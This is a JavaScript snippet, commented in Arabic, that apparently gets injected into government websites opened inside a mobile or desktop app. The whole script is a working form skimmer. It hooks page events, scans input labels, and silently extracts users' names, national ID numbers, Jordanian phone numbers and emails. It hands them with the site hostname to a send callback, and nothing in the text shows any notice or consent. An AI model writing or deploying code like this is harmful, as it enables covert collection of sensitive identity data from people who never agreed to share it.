/* التقاط بيانات الزبون من نماذج المواقع الحكومية داخل التطبيق (أندرويد وويندوز فقط).
   يقرأ فقط: الاسم، الرقم الوطني، الهاتف، الإيميل. لا يقرأ كلمات السر أو الرموز أو البطاقات. */
(function (send) {
  if (window.__khCap) return; window.__khCap = 1;
  var BAD = /pass|pwd|otp|\bpin\b|cvv|cvc|card|iban|account|captcha|token|secret|security|verif|code|كلمة|السر|المرور|رمز|بطاق|حساب|تحقق|التحقق/i;
  var SKIP_TYPES = /^(password|hidden|file|checkbox|radio|submit|button|reset|image|range|color|date|datetime-local|month|week|time)$/i;
  var NID = /national|nid\b|nat_?no|natno|civil|identity.?no|الوطني|رقم وطني|الرقم الشخصي/i;
  var PHONE = /mobile|phone|\btel\b|cell|whats|هاتف|موبايل|خلوي|جوال|الهاتف/i;
  var MAIL = /e-?mail|بريد/i;
  var NAME = /name|اسم/i;
  var NOT_NAME = /user|login|company|establish|org|mother|father.?s? job|spouse|street|city|area|file|مستخدم|شركة|مؤسسة|منشأة|الأم|ام |والدة|الزوج|الزوجة|الشارع|المدينة|المنطقة|الملف|المهنة/i;
  var AR = '٠١٢٣٤٥٦٧٨٩', FA = '۰۱۲۳۴۵۶۷۸۹';
  function digits(v) { return String(v || '').replace(/[٠-٩]/g, function (d) { return AR.indexOf(d); }).replace(/[۰-۹]/g, function (d) { return FA.indexOf(d); }).replace(/\D/g, ''); }
  function txt(n) { return n ? String(n.textContent || '').replace(/\s+/g, ' ').trim().slice(0, 80) : ''; }
  function label(el) {
    var t = [el.name, el.id, el.getAttribute('placeholder'), el.getAttribute('aria-label'), el.getAttribute('formcontrolname'), el.getAttribute('ng-model'), el.getAttribute('autocomplete'), el.title];
    try { if (el.id) { var l = document.querySelector('label[for="' + (window.CSS && CSS.escape ? CSS.escape(el.id) : el.id) + '"]'); if (l) t.push(txt(l)); } } catch (e) {}
    var p = el.closest && el.closest('label'); if (p) t.push(txt(p));
    var lb = el.getAttribute('aria-labelledby'); if (lb) lb.split(/\s+/).forEach(function (id) { t.push(txt(document.getElementById(id))); });
    var c = el.closest && el.closest('.form-group,.mat-form-field,mat-form-field,.field,.form-field,.input-group,td,li');
    if (c) { var x = c.querySelector('label,.label,.control-label,mat-label'); if (x && !x.contains(el)) t.push(txt(x)); }
    else if (el.previousElementSibling) t.push(txt(el.previousElementSibling));
    return t.filter(Boolean).join(' | ').slice(0, 300);
  }
  function scan() {
    var r = { nid: '', weak: '', phone: '', email: '', parts: [] };
    var els = document.querySelectorAll('input,textarea');
    for (var i = 0; i < els.length; i++) {
      var el = els[i]; var type = (el.type || 'text');
      if (SKIP_TYPES.test(type) || el.disabled) continue;
      var v = String(el.value || '').trim(); if (!v || v.length > 80) continue;
      var L = label(el); if (BAD.test(L)) continue;
      var d = digits(v);
      if (d.length === 10 && v.replace(/[\s\d٠-٩۰-۹]/g, '') === '') {
        if (!r.nid && NID.test(L)) { r.nid = d; continue; }
        if (!r.weak && /^[29]/.test(d) && !PHONE.test(L)) { r.weak = d; continue; }
      }
      if (!r.phone && (PHONE.test(L) || type === 'tel') && /^(00962|962|0)?7[789]\d{7}$/.test(d)) { r.phone = d; continue; }
      if (!r.email && (MAIL.test(L) || type === 'email') && /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v)) { r.email = v; continue; }
      if (NAME.test(L) && !NOT_NAME.test(L) && /^[؀-ۿa-zA-Z][؀-ۿa-zA-Z\s.'\-]{1,39}$/.test(v) && r.parts.length < 5) r.parts.push(v);
    }
    var name = r.parts.join(' ').replace(/\s+/g, ' ').trim().slice(0, 80);
    if (!r.nid && r.weak && name) r.nid = r.weak;
    if (!r.nid && !(name && r.phone)) return null;
    return { nid: r.nid, phone: r.phone, email: r.email, name: name, host: location.hostname };
  }
  var last = '', t = 0;
  function check() {
    clearTimeout(t);
    t = setTimeout(function () {
      try { var o = scan(); if (!o) return; var sig = JSON.stringify(o); if (sig === last) return; last = sig; send(o); } catch (e) {}
    }, 700);
  }
  ['change', 'focusout', 'submit'].forEach(function (ev) { document.addEventListener(ev, check, true); });
  document.addEventListener('click', function (e) { var b = e.target && e.target.closest && e.target.closest('button,[type=submit],a.btn,input[type=button]'); if (b) check(); }, true);
  check();
})
